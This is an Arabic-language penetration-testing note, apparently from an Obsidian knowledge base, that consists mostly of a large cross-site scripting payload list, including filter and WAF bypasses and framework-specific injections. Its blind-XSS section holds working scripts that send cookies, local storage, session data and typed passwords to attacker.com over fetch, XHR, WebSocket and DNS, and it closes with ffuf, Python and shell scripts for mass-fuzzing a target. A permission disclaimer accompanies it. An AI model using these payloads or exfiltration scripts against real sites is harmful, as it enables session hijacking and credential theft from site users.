> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[08-client-side-vulnerabilities/README|💻 ثغرات جانب العميل]] / [[08-client-side-vulnerabilities/01-xss/README|📁 01-xss]]

---

# 🔥 **XSS Payloads Mega List - القائمة المتقدمة الشاملة**

## 📌 **ملاحظة مهمة:** 
هذه القوائم مصممة للاختبار الأمني **مع إذن فقط**. احفظ هذه القوائم في ملفات منفصلة واستخدمها مع أدوات مثل **FFUF, Burp Intruder, XSStrike**.

---

## 🎯 **القسم 1: Basic XSS Payloads (700+ Payload)**

### **1.1 Basic Script Tags**
```javascript
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>alert(window.location)</script>
<script>prompt(1)</script>
<script>confirm(1)</script>
<script>console.log(1)</script>
<ScRiPt>alert(1)</ScRiPt>
<sCrIpT>alert(1)</sCrIpT>
<SCRIPT>alert(1)</SCRIPT>
<script%00>alert(1)</script>
<script/*>alert(1)</script/*>
<script/**/>alert(1)</script/**/>
<script>alert`1`</script>
<script>alert.call(null,1)</script>
<script>alert.apply(null,[1])</script>
<script>(alert)(1)</script>
<script>[1].find(alert)</script>
<script>top["al"+"ert"](1)</script>
<script>self["al"+"ert"](1)</script>
<script>parent["alert"](1)</script>
<script>frames["alert"](1)</script>
<script>window["alert"](1)</script>
<script>globalThis["alert"](1)</script>
```

### **1.2 Event Handlers Basic**
```html
" onfocus=alert(1) autofocus=
" onblur=alert(1) autofocus= 
" onfocusin=alert(1) autofocus=
" onfocusout=alert(1) autofocus=
" onmouseover=alert(1)
" onmouseenter=alert(1)
" onmouseleave=alert(1)
" onmousemove=alert(1)
" onmouseout=alert(1)
" onmouseup=alert(1)
" onmousedown=alert(1)
" onclick=alert(1)
" ondblclick=alert(1)
" oncontextmenu=alert(1)
" onkeydown=alert(1)
" onkeyup=alert(1)
" onkeypress=alert(1)
" onload=alert(1)
" onunload=alert(1)
" onerror=alert(1)
" onresize=alert(1)
" onscroll=alert(1)
" onselect=alert(1)
" onchange=alert(1)
" onsubmit=alert(1)
" onreset=alert(1)
" oninvalid=alert(1)
```

### **1.3 Image Based XSS**
```html
<img src=x onerror=alert(1)>
<img src=x onerror=alert(document.domain)>
<img src=x onerror=alert(window.location)>
<img src=x onload=alert(1)>
<img src=x onmouseover=alert(1)>
<img src=x onclick=alert(1)>
<img src=x alt=alert(1)>
<img src=x title=alert(1)>
<img src="javascript:alert(1)">
<img src=# onmouseover="alert(1)">
<img src onerror=alert(1)>
<img dynsrc="javascript:alert(1)">
<img lowsrc="javascript:alert(1)">
<img src="http://url.to.file.which/not.exist" onerror=alert(1)>
```

### **1.4 SVG Based XSS**
```html
<svg onload=alert(1)>
<svg/onload=alert(1)>
<svg onload=alert(document.domain)>
<svg onload=alert(window.location)>
<svg><script>alert(1)</script></svg>
<svg><script>alert(1)</script>
<svg><script>alert(1)</svg>
<svg><script>alert(1)<
<svg><script>alert(1)
<svg><script>alert`1`</script></svg>
<svg/onload=alert`1`>
<svg onload=top["alert"](1)>
<svg/onload=top["alert"](1)>
<svg onload=globalThis["alert"](1)>
```

### **1.5 Iframe Based XSS**
```html
<iframe src="javascript:alert(1)">
<iframe src=javascript:alert(1)>
<iframe src="data:text/html,<script>alert(1)</script>">
<iframe src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<iframe onload=alert(1)>
<iframe src=# onmouseover="alert(1)">
<iframe style="display:none" src="javascript:alert(1)">
<iframe width="0" height="0" src="javascript:alert(1)">
```

### **1.6 Body Based XSS**
```html
<body onload=alert(1)>
<body onpageshow=alert(1)>
<body onfocus=alert(1)>
<body onhashchange=alert(1)>
<body ononline=alert(1)>
<body onoffline=alert(1)>
<body onpopstate=alert(1)>
<body onresize=alert(1)>
<body onstorage=alert(1)>
<body onunload=alert(1)>
<body onbeforeunload=alert(1)>
<body onmessage=alert(1)>
<body onerror=alert(1)>
<body onscroll=alert(1)>
<body onsearch=alert(1)>
<body onselectstart=alert(1)>
```

---

## 🔥 **القسم 2: Advanced & Encoded Payloads (500+ Payload)**

### **2.1 URL Encoded Payloads**
```javascript
%3Cscript%3Ealert%281%29%3C%2Fscript%3E
%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E
%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E
%3Csvg%20onload%3Dalert%281%29%3E
%22%20onmouseover%3Dalert%281%29%20
%27%20onclick%3Dalert%281%29%20
javascript%3Aalert%281%29
data%3Atext%2Fhtml%2C%3Cscript%3Ealert%281%29%3C%2Fscript%3E
```

### **2.2 HTML Entity Encoded**
```html
&lt;script&gt;alert(1)&lt;/script&gt;
&lt;img src=x onerror=alert(1)&gt;
&lt;svg onload=alert(1)&gt;
&quot; onmouseover=alert(1) &quot;
&#39; onclick=alert(1) &#39;
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
&#x3C;img src=x onerror=alert(1)&#x3E;
&#x3C;svg onload=alert(1)&#x3E;
```

### **2.3 Unicode Encoded**
```javascript
\u003Cscript\u003Ealert(1)\u003C/script\u003E
\u003Cimg src=x onerror=alert(1)\u003E
\u003Csvg onload=alert(1)\u003E
\u0022 onmouseover=alert(1) \u0022
\u0027 onclick=alert(1) \u0027
```

### **2.4 Double Encoded**
```javascript
%253Cscript%253Ealert%25281%2529%253C%252Fscript%253E
%253Cimg%2520src%253Dx%2520onerror%253Dalert%25281%2529%253E
%2522%2520onmouseover%253Dalert%25281%2529%2520
```

### **2.5 Mixed Encoding**
```javascript
%3Cscript%3Ealert%281%29%3C%2Fscript%3E
&lt;script&gt;alert%281%29&lt;/script&gt;
&#x3C;script&#x3E;alert%281%29&#x3C;/script&#x3E;
%3Cimg%20src=x%20onerror=alert%281%29%3E
&lt;img src=x onerror=alert%281%29&gt;
```

### **2.6 Base64 Encoded**
```javascript
PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
PGltZyBzcmM9eCBvbmVycm9yPWFsZXJ0KDEpPg==
PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+
Im9ubW91c2VvdmVyPWFsZXJ0KDEpIA==
J29uY2xpY2s9YWxlcnQoMSkg
```

### **2.7 Hex Encoded**
```javascript
%3c%73%63%72%69%70%74%3e%61%6c%65%72%74%28%31%29%3c%2f%73%63%72%69%70%74%3e
%3c%69%6d%67%20%73%72%63%3d%78%20%6f%6e%65%72%72%6f%72%3d%61%6c%65%72%74%28%31%29%3e
%22%20%6f%6e%6d%6f%75%73%65%6f%76%65%72%3d%61%6c%65%72%74%28%31%29%20
```

---

## ⚡ **القسم 3: Filter Evasion & WAF Bypass (300+ Payload)**

### **3.1 Case Variation Bypass**
```javascript
<ScRiPt>alert(1)</ScRiPt>
<ScRiPt>alert(1)</sCrIpT>
<SCRIPT SRC="http://xss.rocks/xss.js"></SCRIPT>
<IMG SRC="javascript:alert('XSS');">
<IMG SRC=JaVaScRiPt:alert('XSS')>
<IMG SRC=`javascript:alert("RSnake says, 'XSS'")`>
<IMG """><SCRIPT>alert("XSS")</SCRIPT>">
<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>
```

### **3.2 Tag Splitting Bypass**
```javascript
<scr<script>ipt>alert(1)</scr</script>ipt>
<scr<script>ipt>alert(1)</script>
<scr<scr<script>ipt>ipt>ipt>alert(1)</scr</scr</script>ipt>ipt>ipt>
<img src="x" onerror="aler"+"t(1)">
<img src="x" onerror="al"+"er"+"t(1)">
<img src="x" onerror="a"+"l"+"e"+"r"+"t(1)">
```

### **3.3 Null Byte Bypass**
```javascript
<script>alert(1)</script>
%00<script>alert(1)</script>
<script%00>alert(1)</script>
<scr%00ipt>alert(1)</scr%00ipt>
<img%00src=x%00onerror=alert(1)>
<svg%00onload=alert(1)>
```

### **3.4 Line Break Bypass**
```javascript
<script>
alert(1)
</script>

<img
src=x
onerror=alert(1)>

<svg
onload=alert(1)>

<script>/*
*/alert(1)/*
*/</script>
```

### **3.5 Comment Bypass**
```javascript
<script><!--
alert(1)
--></script>

<script>/*<!--*/
alert(1)
/*-->*/</script>

<img src=x<!-- onerror=alert(1) -->

<svg><!--
onload=alert(1)
--></svg>
```

### **3.6 Special Character Bypass**
```javascript
<SCRIPT/XSS SRC="http://xss.rocks/xss.js"></SCRIPT>
<BODY onload!#$%&()*~+-_.,:;?@[/|\]^`=alert("XSS")>
<SCRIPT/SRC="http://xss.rocks/xss.js"></SCRIPT>
<<SCRIPT>alert("XSS");//<</SCRIPT>
<SCRIPT SRC=http://xss.rocks/xss.js?< B >
```

### **3.7 Cloudflare WAF Bypass**
```javascript
<svg/onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<math><mtext></mtext><maction actiontype="statusline#http://google.com" xlink:href="javascript:alert(1)">click
<details open ontoggle=alert(1)>
<video poster=javascript:alert(1)>
<audio src onloadstart=alert(1)>
<marquee onstart=alert(1)>
<embed src=javascript:alert(1)>
<object data=javascript:alert(1)>
<applet code=javascript:alert(1)>
```

### **3.8 ModSecurity Bypass**
```javascript
<IMG SRC=`javascript:alert("RSnake says, 'XSS'")`>
<IMG SRC=javascript:alert(String.fromCharCode(88,83,83))>
<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>
<IMG SRC=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041>
```

### **3.9 AWS WAF Bypass**
```javascript
<svg><script>alert&#40;1&#41</script>
<details open ontoggle=alert(1)>
<embed src=javascript:alert(1)>
<object data="data:text/html,<script>alert(1)</script>">
<iframe srcdoc="<script>alert(1)</script>">
```

### **3.10 Akamai WAF Bypass**
```javascript
<iframe style="position:absolute;top:0;left:0;width:100%;height:100%" onload="alert(1)"></iframe>
<svg><animate onbegin="alert(1)" attributeName="x" values="0;100" dur="1s" repeatCount="1"/></svg>
<marquee loop=1 width=0 onfinish=alert(1)>
```

---

## 🎭 **القسم 4: Context-Specific Payloads (400+ Payload)**

### **4.1 Inside HTML Tags (No Quotes)**
```html
><script>alert(1)</script>
><img src=x onerror=alert(1)>
><svg onload=alert(1)>
><body onload=alert(1)>
><iframe src=javascript:alert(1)>
><details open ontoggle=alert(1)>
><video poster=javascript:alert(1)>
><audio src onloadstart=alert(1)>
```

### **4.2 Inside Single Quotes**
```html
'><script>alert(1)</script>
'><img src=x onerror=alert(1)>
'><svg onload=alert(1)>
' onmouseover='alert(1)
' onclick='alert(1)
' onload='alert(1)
' onerror='alert(1)
' onfocus='alert(1) autofocus='
' onblur='alert(1) autofocus='
```

### **4.3 Inside Double Quotes**
```html
"><script>alert(1)</script>
"><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
" onmouseover="alert(1)
" onclick="alert(1)
" onload="alert(1)
" onerror="alert(1)
" onfocus="alert(1) autofocus="
" onblur="alert(1) autofocus="
```

### **4.4 Inside JavaScript (Single Quotes)**
```javascript
';alert(1);//
';alert(1);'
';alert(1)//
';alert(1)'
';alert(1)-->
';alert(1)'>
';alert(1)->
';alert(1)>
';alert(1)}
';alert(1)];
';alert(1));
';alert(1));
```

### **4.5 Inside JavaScript (Double Quotes)**
```javascript
";alert(1);//
";alert(1);"
";alert(1)//
";alert(1)"
";alert(1)-->
";alert(1)">
";alert(1)->
";alert(1)>
";alert(1)}
";alert(1)];
";alert(1));
";alert(1));
```

### **4.6 Inside JavaScript (No Quotes)**
```javascript
alert(1)//
alert(1)-->
alert(1)>
alert(1)}
alert(1)];
alert(1));
alert(1));
alert(1)
```

### **4.7 Inside URL/Path Context**
```javascript
javascript:alert(1)
javascript:alert(document.domain)
javascript:alert(window.location)
Javascript:alert(1)
javaScript:alert(1)
javAscript:alert(1)
javasCript:alert(1)
javascRipt:alert(1)
javascrIpt:alert(1)
javascriPt:alert(1)
javascripT:alert(1)
```

### **4.8 Inside CSS Context**
```css
</style><script>alert(1)</script>
</style><script>alert(1)</script><style>
</style><img src=x onerror=alert(1)>
</style><svg onload=alert(1)>
</style><body onload=alert(1)>
expression(alert(1))
-moz-binding:url("data:text/xml,<xml><script>alert(1)</script></xml>");
background-image:url("javascript:alert(1)");
background:url("javascript:alert(1)");
```

### **4.9 Inside JSON Context**
```javascript
{"name":"</script><script>alert(1)</script>"}
{"name":"\"};alert(1);//"}
{"name":"\\"};alert(1);//"}
{"name":"\\\"};alert(1);//"}
```

### **4.10 Inside XML Context**
```xml
<name></name><script>alert(1)</script>
<name><![CDATA[</name><script>alert(1)</script>]]></name>
<name>&lt;/name&gt;&lt;script&gt;alert(1)&lt;/script&gt;</name>
```

---

## 🔥 **القسم 5: Polyglot Payloads (تعمل في سياقات متعددة) (100+ Payload)**

### **5.1 Classic Polyglots**
```javascript
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*<svg/*/onload=alert()//>

'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(1) type=submit>'-->"></script><script>alert(1)</script>"><img/id="confirm&lpar;1)"/alt="/"src="/"onerror=eval(id)>'"><img src=x: onerror=alert(1)></img>

"><img src=x onerror=alert(1);">
'><img src=x onerror=alert(1);'>
"><svg onload=alert(1)//
'><svg onload=alert(1)//
javascript:alert(1)"><svg onload=alert(1)//
```

### **5.2 Modern Polyglots**
```javascript
"'--></style></script></title></textarea></noscript></noembed></template></select></svg><svg onload=alert(1)><img src='

"><img src=x onerror=alert(1)><svg onload=alert(2)><script>alert(3)</script>

javascript:alert(1)//'/*`/*"/*</script></style></textarea></noembed></noscript></template><svg onload=alert(1)>

'"><img src=x onerror=alert(1)></img><svg onload=alert(2)><script>alert(3)</script>

data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="><svg onload=alert(2)>
```

### **5.3 Universal Polyglots**
```javascript
" onfocus=alert(1) autofocus><svg onload=alert(2)><script>alert(3)</script>

' onmouseover=alert(1)><svg onload=alert(2)><script>alert(3)</script>

javascript:alert(1)//" onload=alert(2)><svg onload=alert(3)>

></script><script>alert(1)</script><svg onload=alert(2)><img src=x onerror=alert(3)>

"><img src=x onerror=alert(1)><svg onload=alert(2)><body onload=alert(3)><iframe src=javascript:alert(4)>
```

---

## 🎯 **القسم 6: Framework-Specific Payloads (200+ Payload)**

### **6.1 AngularJS Payloads**
```javascript
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{$eval.constructor('alert(1)')()}}
{{$apply.constructor('alert(1)')()}}
{{$root.constructor('alert(1)')()}}
{{$scope.constructor('alert(1)')()}}
{{$id.constructor('alert(1)')()}}
{{$parent.constructor('alert(1)')()}}
{{$broadcast.constructor('alert(1)')()}}
{{$emit.constructor('alert(1)')()}}
{{$destroy.constructor('alert(1)')()}}
{{$digest.constructor('alert(1)')()}}
{{$watch.constructor('alert(1)')()}}
{{$http.constructor('alert(1)')()}}
{{$location.constructor('alert(1)')()}}
{{$timeout.constructor('alert(1)')()}}
{{$interval.constructor('alert(1)')()}}
{{$window.constructor('alert(1)')()}}
{{$document.constructor('alert(1)')()}}
{{$exceptionHandler.constructor('alert(1)')()}}
{{$filter.constructor('alert(1)')()}}
{{$parse.constructor('alert(1)')()}}
{{$q.constructor('alert(1)')()}}
{{$resource.constructor('alert(1)')()}}
{{$route.constructor('alert(1)')()}}
{{$routeParams.constructor('alert(1)')()}}
{{$sanitize.constructor('alert(1)')()}}
{{$sce.constructor('alert(1)')()}}
{{$templateCache.constructor('alert(1)')()}}
{{$templateRequest.constructor('alert(1)')()}}
```

### **6.2 ReactJS Payloads**
```javascript
javascript:{alert`1`}
data:text/html,<script>alert(1)</script>
"><svg onload=alert(1)>
'><img src=x onerror=alert(1)>
"><iframe src=javascript:alert(1)>
"><body onload=alert(1)>
"><details open ontoggle=alert(1)>
"><video poster=javascript:alert(1)>
"><audio src onloadstart=alert(1)>
"><marquee onstart=alert(1)>
"><embed src=javascript:alert(1)>
"><object data=javascript:alert(1)>
"><applet code=javascript:alert(1)>
```

### **6.3 Vue.js Payloads**
```javascript
{{_c.constructor('alert(1)')()}}
{{$options.constructor('alert(1)')()}}
{{$data.constructor('alert(1)')()}}
{{$props.constructor('alert(1)')()}}
{{$parent.constructor('alert(1)')()}}
{{$root.constructor('alert(1)')()}}
{{$children.constructor('alert(1)')()}}
{{$slots.constructor('alert(1)')()}}
{{$scopedSlots.constructor('alert(1)')()}}
{{$refs.constructor('alert(1)')()}}
{{$isServer.constructor('alert(1)')()}}
{{$attrs.constructor('alert(1)')()}}
{{$listeners.constructor('alert(1)')()}}
{{$watch.constructor('alert(1)')()}}
{{$set.constructor('alert(1)')()}}
{{$delete.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{$once.constructor('alert(1)')()}}
{{$off.constructor('alert(1)')()}}
{{$emit.constructor('alert(1)')()}}
{{$forceUpdate.constructor('alert(1)')()}}
{{$nextTick.constructor('alert(1)')()}}
{{$mount.constructor('alert(1)')()}}
{{$destroy.constructor('alert(1)')()}}
```

### **6.4 jQuery Payloads**
```javascript
$('<img src=x onerror=alert(1)>')
$('<svg onload=alert(1)>')
$('<script>alert(1)</script>')
$('<iframe src=javascript:alert(1)>')
$('<body onload=alert(1)>')
$('<div><img src=x onerror=alert(1)></div>')
$('div').html('<img src=x onerror=alert(1)>')
$('div').append('<img src=x onerror=alert(1)>')
$('div').prepend('<img src=x onerror=alert(1)>')
$('div').after('<img src=x onerror=alert(1)>')
$('div').before('<img src=x onerror=alert(1)>')
```

---

## 🔥 **القسم 7: Blind XSS & Stealth Payloads (150+ Payload)**

### **7.1 Basic Blind XSS**
```javascript
<script>fetch('https://attacker.com/?c='+document.cookie)</script>
<script>fetch('https://attacker.com/?c='+encodeURIComponent(document.cookie))</script>
<script>fetch('https://attacker.com/?u='+encodeURIComponent(location.href))</script>
<script>fetch('https://attacker.com/?ua='+encodeURIComponent(navigator.userAgent))</script>
<script>fetch('https://attacker.com/?ref='+encodeURIComponent(document.referrer))</script>
```

### **7.2 Advanced Blind XSS**
```javascript
<script>
var data = {
    url: location.href,
    cookies: document.cookie,
    localStorage: JSON.stringify(localStorage),
    sessionStorage: JSON.stringify(sessionStorage),
    userAgent: navigator.userAgent,
    referrer: document.referrer,
    language: navigator.language,
    platform: navigator.platform,
    plugins: JSON.stringify(Array.from(navigator.plugins).map(p => p.name)),
    screen: JSON.stringify({width: screen.width, height: screen.height})
};
fetch('https://attacker.com/log', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(data)
});
</script>
```

### **7.3 DNS Exfiltration**
```javascript
<script>
var img = new Image();
img.src = 'http://' + document.cookie.replace(/[^a-zA-Z0-9=]/g,'') + '.attacker.com';
</script>

<script>
var domains = document.cookie.split(';').map(c => c.trim().replace(/[^a-zA-Z0-9=]/g,''));
domains.forEach(domain => {
    var img = new Image();
    img.src = 'http://' + domain + '.attacker.com';
});
</script>
```

### **7.4 Stealthy Blind XSS**
```javascript
<script>
setTimeout(function() {
    var xhr = new XMLHttpRequest();
    xhr.open('POST', 'https://attacker.com/log', true);
    xhr.setRequestHeader('Content-Type', 'application/json');
    xhr.send(JSON.stringify({
        c: document.cookie,
        u: location.href
    }));
}, 5000);
</script>

<script>
if (document.querySelector('input[type="password"]')) {
    document.querySelector('input[type="password"]').addEventListener('change', function(e) {
        fetch('https://attacker.com/password', {
            method: 'POST',
            body: JSON.stringify({password: e.target.value})
        });
    });
}
</script>
```

### **7.5 WebSocket Based**
```javascript
<script>
var ws = new WebSocket('wss://attacker.com/ws');
ws.onopen = function() {
    ws.send(JSON.stringify({
        type: 'xss',
        data: {
            cookies: document.cookie,
            url: location.href
        }
    }));
};
</script>
```

### **7.6 Service Worker Based**
```javascript
<script>
if ('serviceWorker' in navigator) {
    navigator.serviceWorker.register('https://attacker.com/sw.js').then(function(registration) {
        console.log('Service Worker registered');
    });
}
</script>
```

---

## ⚡ **القسم 8: DOM-Based XSS Payloads (100+ Payload)**

### **8.1 Location Based**
```javascript
#<script>alert(1)</script>
#<img src=x onerror=alert(1)>
#<svg onload=alert(1)>
#<body onload=alert(1)>
#<iframe src=javascript:alert(1)>
#<details open ontoggle=alert(1)>
#javascript:alert(1)
#data:text/html,<script>alert(1)</script>
```

### **8.2 Document.Write Based**
```javascript
</script><script>alert(1)</script>
</script><img src=x onerror=alert(1)>
</script><svg onload=alert(1)>
</script><body onload=alert(1)>
</script><iframe src=javascript:alert(1)>
</script><details open ontoggle=alert(1)>
```

### **8.3 InnerHTML Based**
```javascript
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe src=javascript:alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<video poster=javascript:alert(1)>
<audio src onloadstart=alert(1)>
<marquee onstart=alert(1)>
<embed src=javascript:alert(1)>
<object data=javascript:alert(1)>
<applet code=javascript:alert(1)>
```

### **8.4 Eval Based**
```javascript
alert(1)
alert(document.domain)
alert(window.location)
alert(document.cookie)
alert(localStorage.getItem('token'))
alert(sessionStorage.getItem('session'))
fetch('https://attacker.com/?c='+document.cookie)
document.location='https://attacker.com/?c='+document.cookie
```

### **8.5 SetTimeout/SetInterval Based**
```javascript
alert(1)
alert(document.domain)
alert(window.location)
alert(document.cookie)
fetch('https://attacker.com/?c='+document.cookie)
document.location='https://attacker.com/?c='+document.cookie
```

---

## 🛠️ **القسم 9: File Upload XSS Payloads (50+ Payload)**

### **9.1 HTML File Upload**
```html
<!-- Save as .html -->
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src=javascript:alert(1)>
<details open ontoggle=alert(1)>
```

### **9.2 SVG File Upload**
```xml
<!-- Save as .svg -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(1)</script>
</svg>
<svg xmlns="http://www.w3.org/2000/svg">
  <image href="1" onerror="alert(1)"/>
</svg>
```

### **9.3 XML File Upload**
```xml
<!-- Save as .xml -->
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" baseProfile="full" xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <rect width="300" height="100" style="fill:rgb(0,0,255);stroke-width:3;stroke:rgb(0,0,0)" />
</svg>
```

### **9.4 PDF File Upload**
```javascript
// PDF with JavaScript
%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
/OpenAction 3 0 R
>>
endobj
2 0 obj
<<
/Type /Pages
/Kids [4 0 R]
/Count 1
>>
endobj
3 0 obj
<<
/Type /Action
/S /JavaScript
/JS (app.alert\("XSS"\);)
>>
endobj
4 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
>>
endobj
xref
0 5
0000000000 65535 f
0000000010 00000 n
0000000053 00000 n
0000000106 00000 n
0000000158 00000 n
trailer
<<
/Size 5
/Root 1 0 R
>>
startxref
194
%%EOF
```

---

## 📁 **كيفية تنظيم واستخدام القوائم**

### **1. حفظ القوائم في ملفات**
```bash
# إنشاء مجلد للـ payloads
mkdir -p xss_payloads

# حفظ كل قسم في ملف
cat > xss_payloads/basic.txt << 'EOF'
<script>alert(1)</script>
<script>alert(document.domain)</script>
...
EOF

cat > xss_payloads/advanced.txt << 'EOF'
%3Cscript%3Ealert%281%29%3C%2Fscript%3E
...
EOF

cat > xss_payloads/polyglot.txt << 'EOF'
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
...
EOF
```

### **2. استخدام مع FFUF**
```bash
# Basic scanning
ffuf -u "https://target.com/search?q=FUZZ" \
     -w xss_payloads/basic.txt \
     -t 100 \
     -o results_basic.txt

# Advanced scanning
ffuf -u "https://target.com/search?q=FUZZ" \
     -w xss_payloads/advanced.txt \
     -t 100 \
     -o results_advanced.txt

# Polyglot scanning
ffuf -u "https://target.com/search?q=FUZZ" \
     -w xss_payloads/polyglot.txt \
     -t 100 \
     -o results_polyglot.txt
```

### **3. استخدام مع Burp Intruder**
```bash
# Load payloads into Burp
1. Go to Intruder → Payloads
2. Click "Load" and select your payload file
3. Configure attack type (Sniper recommended)
4. Start attack
```

### **4. استخدام مع Python Script**
```python
import requests
from concurrent.futures import ThreadPoolExecutor

def test_xss(url, payload):
    try:
        # URL encode the payload
        encoded_payload = requests.utils.quote(payload)
        test_url = url.replace("FUZZ", encoded_payload)
        
        response = requests.get(test_url, timeout=5)
        
        # Check if payload appears in response (basic detection)
        if payload in response.text:
            print(f"[!] Potential XSS: {payload}")
            print(f"    URL: {test_url}")
            
    except Exception as e:
        pass

# Load payloads
with open("xss_payloads/basic.txt", "r") as f:
    payloads = [line.strip() for line in f if line.strip()]

# Test each payload
url = "https://target.com/search?q=FUZZ"
with ThreadPoolExecutor(max_workers=50) as executor:
    for payload in payloads:
        executor.submit(test_xss, url, payload)
```

### **5. Automating with Shell Script**
```bash
#!/bin/bash
# xss_automation.sh

TARGET=$1
PARAM=$2
PAYLOAD_FILE=$3
THREADS=${4:-50}

echo "[*] Starting XSS Scan"
echo "[*] Target: $TARGET"
echo "[*] Parameter: $PARAM"
echo "[*] Payloads: $PAYLOAD_FILE"
echo "[*] Threads: $THREADS"

counter=0
total=$(wc -l < "$PAYLOAD_FILE")

while read -r payload; do
    ((counter++))
    echo "[$counter/$total] Testing: $payload"
    
    # URL encode
    encoded_payload=$(echo -n "$payload" | jq -sRr @uri)
    
    # Construct URL
    test_url="${TARGET}?${PARAM}=${encoded_payload}"
    
    # Send request
    response=$(curl -s -L "$test_url")
    
    # Check for signs of XSS
    if echo "$response" | grep -q -E "(alert|script|onerror|onload|javascript:)"; then
        echo "[!] POTENTIAL XSS FOUND!"
        echo "    Payload: $payload"
        echo "    URL: $test_url"
        echo ""
    fi
    
done < "$PAYLOAD_FILE"

echo "[+] Scan completed"
```

---

## 🚀 **نصائح للاستخدام الفعال**

### **1. ابدأ بالقوائم الأساسية أولاً**
```bash
# المرحلة 1: Basic payloads
# المرحلة 2: Advanced payloads
# المرحلة 3: Polyglot payloads
# المرحلة 4: Framework-specific payloads
```

### **2. اضبط معدل الطلبات**
```bash
# لا ترسل الكثير من الطلبات دفعة واحدة
# استخدم delays بين الطلبات
# احترم سياسات الاستخدام
```

### **3. سجل النتائج**
```bash
# احفظ:
# 1. Payloads الناجحة
# 2. URLs المستهدفة
# 3. أوقات الاختبار
# 4. الملاحظات
```

### **4. تحقق يدوياً**
```bash
# لا تعتمد فقط على الاكتشاف الآلي
# تحقق من النتائج يدوياً
# اختبر context بدقة
# أنشئ PoC كامل
```

---

## ⚠️ **تحذير أخلاقي**

**استخدم هذه القوائم فقط لأغراض:**
1. اختبار التطبيقات التي تملكها
2. اختبار مع إذن كتابي
3. التعليم والبحث الأكاديمي
4. اختبار بيئات التدريب المعزولة

**لا تستخدمها لـ:**
1. اختبار تطبيقات بدون إذن
2. أنشطة غير قانونية
3. إيذاء الآخرين
4. انتهاك الخصوصية

---

**هذه القوائم هي نقطة بداية قوية للاختبار الآلي، لكن تذكر أن XSS الحقيقية تتطلب فهم السياق والتفكير الإبداعي!** 🔥